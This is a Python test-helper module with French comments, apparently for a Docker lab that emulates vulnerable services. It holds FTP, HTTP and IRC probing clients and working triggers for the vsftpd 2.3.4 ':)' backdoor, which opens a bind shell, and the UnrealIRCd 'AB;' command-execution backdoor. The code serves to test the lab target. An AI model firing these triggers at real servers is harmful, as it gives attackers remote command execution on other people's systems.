"""Petits clients de protocole en stdlib pur, pour sonder la cible sans dépendre de Metasploit ni d'un client
système. Volontairement minimaux : juste assez pour vérifier ce qu'un vrai module Metasploit observerait.
"""
from __future__ import annotations

import http.client
import socket
import time

from conftest import HOSTNAME

HOST = "127.0.0.1"


def recvline(sock: socket.socket, timeout: float = 5) -> bytes:
    sock.settimeout(timeout)
    buf = b""
    while not buf.endswith(b"\n"):
        chunk = sock.recv(4096)
        if not chunk:
            break
        buf += chunk
    return buf


# --------------------------------------------------------------------------- FTP

class Ftp:
    def __init__(self, port: int, timeout: float = 5) -> None:
        self.sock = socket.create_connection((HOST, port), timeout)
        self.banner = recvline(self.sock, timeout).decode()

    def cmd(self, line: str) -> str:
        self.sock.sendall((line + "\r\n").encode())
        return recvline(self.sock).decode()

    def close(self) -> None:
        self.sock.close()


# PASV n'est utilisable qu'en PASSIVE (aucune commande ``PORT``) et avec LIST/RETR, pas avec les commandes de la
# seule voie de contrôle (USER/PASS/bind shell) : ``Ftp`` ci-dessus suffit pour tout le reste. Pour LIST/RETR, voir
# ``_ftp_data_via_prober`` : le ``127.0.0.1:<port publié>`` du process pytest ne peut pas joindre l'IP que PASV
# annonce (celle de la cible *sur le réseau Docker*, voir ``Session._open_data`` dans ``services/ftp/server.py``)
# — un problème de NAT classique du FTP passif, qu'un conteneur du même réseau Docker n'a pas (``Target.prober``).
def _ftp_data_via_prober(target, command: str) -> bytes:
    script = f"""
import socket, sys
s = socket.create_connection(({HOSTNAME!r}, 21), 5)
s.recv(1024)
s.sendall(b"USER anonymous\\r\\n"); s.recv(1024)
s.sendall(b"PASS x\\r\\n"); s.recv(1024)
s.sendall(b"PASV\\r\\n")
reply = s.recv(1024).decode()
nums = reply[reply.index("(") + 1: reply.index(")")].split(",")
ip, port = ".".join(nums[:4]), int(nums[4]) * 256 + int(nums[5])
data = socket.create_connection((ip, port), 5)
s.sendall({command!r}.encode() + b"\\r\\n")
line = s.recv(1024).decode()
if not line.startswith("150"):
    sys.exit(0)   # pas de canal de données ouvert côté serveur (ex. 550) : rien à lire
data.settimeout(5)
out = b""
try:
    while (chunk := data.recv(4096)):
        out += chunk
except TimeoutError:
    pass
sys.stdout.buffer.write(out)
"""
    code, out = target.prober.exec_run(["python3", "-c", script])
    if code != 0:
        raise AssertionError(f"sonde {command!r} en échec (code {code}) : {out!r}")
    return out


def ftp_retr_via_prober(target, filename: str) -> bytes:
    return _ftp_data_via_prober(target, f"RETR {filename}")


def ftp_list_via_prober(target) -> str:
    return _ftp_data_via_prober(target, "LIST").decode(errors="replace")


def ftp_backdoor_shell(ftp_port: int, backdoor_port: int) -> socket.socket:
    """Déclenche la porte dérobée vsftpd 2.3.4 (``USER`` contenant ``:)``) et renvoie le socket connecté au shell
    ouvert sur le port 6200 (bind shell : on y lit et écrit directement, pas de connexion de retour)."""
    ftp = Ftp(ftp_port)
    ftp.cmd("USER x:)")
    ftp.cmd("PASS x")
    ftp.close()
    time.sleep(1)   # fenêtre d'ouverture du bind shell (voir _spawn_backdoor_shell dans services/ftp/server.py)
    return socket.create_connection((HOST, backdoor_port), 5)


def shell_run(shell: socket.socket, command: str, wait: float = 1.5) -> str:
    """Envoie une commande à un bind shell déjà ouvert (vsftpd) et lit ce qu'elle a produit."""
    shell.sendall((command + "\n").encode())
    time.sleep(wait)
    shell.settimeout(2)
    out = b""
    try:
        while (chunk := shell.recv(4096)):
            out += chunk
    except TimeoutError:
        pass
    return out.decode(errors="replace")


# --------------------------------------------------------------------------- HTTP

def http_get(port: int, path: str) -> tuple[int, dict, bytes]:
    conn = http.client.HTTPConnection(HOST, port, timeout=5)
    conn.request("GET", path)
    r = conn.getresponse()
    body = r.read()
    headers = dict(r.getheaders())
    conn.close()
    return r.status, headers, body


# --------------------------------------------------------------------------- IRC

def irc_connect(port: int) -> socket.socket:
    """Les deux lignes ``NOTICE AUTH`` d'accueil peuvent arriver dans le même paquet TCP : on lit tant qu'on n'a
    pas deux lignes complètes, pas deux fois une ligne (qui perdrait la seconde si elles sont coalescées)."""
    s = socket.create_connection((HOST, port), 5)
    s.settimeout(5)
    buf = b""
    while buf.count(b"\n") < 2:
        chunk = s.recv(4096)
        if not chunk:
            break
        buf += chunk
    return s


def irc_register(sock: socket.socket, nick: str = "testbot") -> str:
    sock.sendall(f"NICK {nick}\r\n".encode())
    out = b""
    sock.settimeout(3)
    try:
        while len(out.splitlines()) < 3:
            out += sock.recv(4096)
    except TimeoutError:
        pass
    return out.decode(errors="replace")


def irc_version(sock: socket.socket) -> str:
    sock.sendall(b"VERSION\r\n")
    return recvline(sock).decode()


def irc_backdoor(sock: socket.socket, command: str) -> None:
    """Déclenche la porte dérobée UnrealIRCd (``AB;``) sans attendre de réponse : le payload est exécuté détaché,
    sans canal de sortie (voir ``_run_backdoor`` dans ``services/irc/server.py``). Pour observer son effet, faire
    écrire la commande dans un fichier puis le lire (``Target.exec_root``, en root, après coup)."""
    sock.sendall(f"AB;{command}\n".encode())
